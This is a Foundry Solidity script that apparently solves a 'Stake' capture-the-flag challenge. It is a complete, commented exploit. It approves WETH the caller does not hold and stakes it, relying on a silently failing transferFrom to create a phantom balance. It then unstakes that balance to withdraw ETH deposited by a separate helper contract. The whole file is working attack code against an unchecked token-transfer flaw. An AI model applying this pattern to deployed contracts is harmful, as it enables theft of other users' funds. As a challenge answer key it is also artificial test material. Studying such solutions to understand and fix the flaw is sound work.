// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import {ETHStaker} from "src/ETHStaker.sol";
import {IStake} from"interfaces/IStake.sol";

interface IWETH {
    function approve(address spender, uint256 amount) external returns (bool);
}


contract SolveStake is Script {
    address stakeAddress = vm.envAddress("STAKE_ADDRESS");
    address wethAddress  = vm.envAddress("WETH_ADDRESS");

    function run() external {
        vm.startBroadcast();

        IStake stake = IStake(stakeAddress);
        IWETH  weth  = IWETH(wethAddress);

        // Step 1: Deploy helper and stake 0.003 ETH from it.
        // This puts ETH into the contract under a different address's UserStake,
        // so it won't be affected when we unstake our own balance.
        ETHStaker helper = new ETHStaker{value: 0.003 ether}();
        helper.stake(stakeAddress);

        // Step 2: Approve the Stake contract to spend our WETH.
        // We don't actually hold any WETH — we just need the allowance
        // to pass the require check in StakeWETH.
        weth.approve(stakeAddress, 0.002 ether);

        // Step 3: StakeWETH — allowance check passes, totalStaked and
        // UserStake[us] are inflated by 0.002, but transferFrom fails
        // silently because we hold no WETH.
        stake.StakeWETH(0.002 ether);

        // Step 4: Unstake our 0.002 phantom balance. The contract pays us
        // from the helper's 0.003 ETH deposit, leaving 0.001 ETH behind.
        stake.Unstake(0.002 ether);

        vm.stopBroadcast();
    }
}
